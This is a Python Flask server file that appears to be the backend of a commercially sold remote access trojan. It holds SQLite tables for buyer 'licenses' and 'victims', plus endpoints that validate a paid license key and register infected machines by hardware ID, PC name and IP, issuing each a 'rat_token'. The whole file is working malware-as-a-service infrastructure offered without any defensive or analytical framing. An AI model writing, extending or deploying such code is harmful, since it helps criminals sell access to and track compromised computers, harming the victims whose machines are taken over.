from flask import Flask, request, jsonify
import sqlite3
import uuid
import time

app = Flask(__name__)

def init_db():
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS licenses (
        id TEXT PRIMARY KEY,
        buyer_id INTEGER,
        expires_at INTEGER,
        status TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS victims (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        license_id TEXT,
        hardware_id TEXT,
        pc_name TEXT,
        ip TEXT,
        rat_token TEXT,
        first_seen INTEGER
    )''')
    conn.commit()
    conn.close()

init_db()

@app.route('/')
def home():
    return '✅ Сервер работает!'

@app.route('/api/check_license', methods=['POST'])
def check_license():
    data = request.json
    license_key = data.get('license_key')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute("SELECT * FROM licenses WHERE id=? AND expires_at > ? AND status='active'", 
              (license_key, int(time.time())))
    license = c.fetchone()
    conn.close()
    
    if license:
        return jsonify({'status': 'active'})
    else:
        return jsonify({'status': 'invalid'})

@app.route('/api/register', methods=['POST'])
def register():
    data = request.json
    license_key = data.get('license_key')
    hardware_id = data.get('hardware_id')
    pc_name = data.get('pc_name')
    ip = data.get('ip')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    
    c.execute("SELECT * FROM licenses WHERE id=? AND expires_at > ? AND status='active'", 
              (license_key, int(time.time())))
    license = c.fetchone()
    
    if not license:
        conn.close()
        return jsonify({'status': 'error', 'message': 'Invalid license'})
    
    rat_token = str(uuid.uuid4()).replace('-', '')[:16]
    
    c.execute("INSERT INTO victims (license_id, hardware_id, pc_name, ip, rat_token, first_seen) VALUES (?,?,?,?,?,?)",
              (license_key, hardware_id, pc_name, ip, rat_token, int(time.time())))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success', 'rat_token': rat_token})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
